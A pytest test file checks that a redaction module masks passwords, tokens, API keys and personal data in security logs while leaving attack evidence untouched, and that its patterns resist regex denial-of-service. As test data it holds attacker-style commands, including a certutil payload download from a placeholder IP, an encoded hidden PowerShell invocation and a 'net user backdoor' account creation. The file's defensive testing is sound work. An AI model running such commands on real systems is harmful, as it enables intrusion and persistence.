"""Redaction before AI: secrets and personal data are masked; evidence is kept."""

import pytest

from app.ai.redact import redact, redact_data


@pytest.mark.parametrize(
    ("text", "secret", "label"),
    [
        ("net user backdoor Sup3rS3cret! /add", "Sup3rS3cret!", "password"),
        (
            r"net use \\fs01\c$ /user:corp\admin Winter2026! /persistent:no",
            "Winter2026!",
            "password",
        ),
        ("mysql -u root --password=hunter2 -h 10.0.0.5", "hunter2", "password"),
        (r"psexec \\host -u admin -p Passw0rd cmd", "Passw0rd", "password"),
        ("runas /user:admin /password:Pa55word cmd", "Pa55word", "password"),
        ('ConvertTo-SecureString "P@ss1" -AsPlainText -Force', "P@ss1", "password"),
        ("Server=db;User Id=app;Password=s3cr3t;", "s3cr3t", "password"),
        ("postgres://app:s3cr3tpw@db.internal:5432/prod", "s3cr3tpw", "password"),
        ("Authorization: Bearer abcdefghijklmnop1234567890", "abcdefghijklmnop1234567890", "token"),
        (
            "token eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N",
            "eyJhbGci",
            "token",
        ),
        ("aws AKIAIOSFODNN7EXAMPLE", "AKIAIOSFODNN7EXAMPLE", "api_key"),
        ("key=AIzaSyA1234567890abcdefghijklmnopqrstuv", "AIzaSyA1234567890", "api_key"),
        ("export OPENAI=sk-proj-abcdefghijklmnopqrstuvwxyz123456", "sk-proj-abc", "api_key"),
        ("ghp_abcdefghijklmnopqrstuvwxyz0123456789AB", "ghp_abcdef", "api_key"),
        ("mail jane.doe@example.com today", "jane.doe@example.com", "email"),
        ("card 4111 1111 1111 1111 on file", "4111 1111 1111 1111", "card"),
        ("ssn 123-45-6789", "123-45-6789", "ssn"),
        (
            "-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEA\n-----END RSA PRIVATE KEY-----",
            "MIIEpAIBAAKCAQEA",
            "private_key",
        ),
    ],
)
def test_secrets_and_personal_data_are_masked(text, secret, label):
    masked, count = redact(text)
    assert secret not in masked
    assert f"[REDACTED:{label}]" in masked
    assert count == 1


@pytest.mark.parametrize(
    "text",
    [
        "2026-12-09T20:46:20Z event 4625 from 10.20.9.9 on WS-07 for jdoe, port 443",
        "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",
        "order 1234567890123 failed Luhn so it isn't a card",
        "ping -p 22 10.0.0.1 and phone 555-123-4567",
        "C:\\Windows\\System32\\certutil.exe -urlcache -f http://192.0.2.250/a.exe a.exe",
        "query x1f3a9.cdn-sync.example TXT NOERROR",
    ],
)
def test_evidence_is_left_alone(text):
    assert redact(text) == (text, 0)


def test_masked_values_are_not_masked_twice():
    assert redact("mysql --password=hunter2")[1] == 1


def test_nested_data_is_redacted_and_counted_and_keys_kept():
    data = {
        "events": [{"command_line": "net user x Secr3t! /add", "src_ip": "10.0.0.5"}],
        "note": "found password=abc123 in the script",
        "count": 3,
    }
    masked, count = redact_data(data)
    assert count == 2
    assert masked["events"][0]["src_ip"] == "10.0.0.5" and masked["count"] == 3
    assert "Secr3t!" not in str(masked) and "abc123" not in str(masked)


# Long hostile inputs: every pattern must stay linear. Redaction runs on whole uploaded
# documents (up to 300,000 characters) inside the request.
HOSTILE = {
    "email-like run with no domain": "a." * 150_000 + "@",
    "digits and dashes": "1-" * 150_000,
    "url-scheme-like run with no ://": "ab+" * 100_000,
    "jwt prefixes": "-eyJ" * 75_000,
    "repeated /user:": "/user:" * 50_000,
    "repeated net user": "net user " * 33_000,
    "repeated password=": "password=" * 33_000,
    "private key header without end": "-----BEGIN RSA PRIVATE KEY-----" + "A" * 299_000,
}


@pytest.mark.parametrize("text", HOSTILE.values(), ids=HOSTILE.keys())
def test_redaction_is_linear_on_hostile_documents(text):
    import time

    start = time.perf_counter()
    redact(text)
    assert time.perf_counter() - start < 2.0


def test_bounded_patterns_still_catch_real_values():
    text = (
        "mail j.doe+soc@corp.example.com; db postgres://svc_app:S3cr3t!@db.internal:5432/x; "
        "token eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9P "
        "and net use \\\\fs01 /user:CORP\\svc Passw0rd!"
    )
    out, n = redact(text)
    for secret in ("j.doe+soc@corp.example.com", "S3cr3t!", "eyJhbGci", "Passw0rd!"):
        assert secret not in out
    assert n == 4
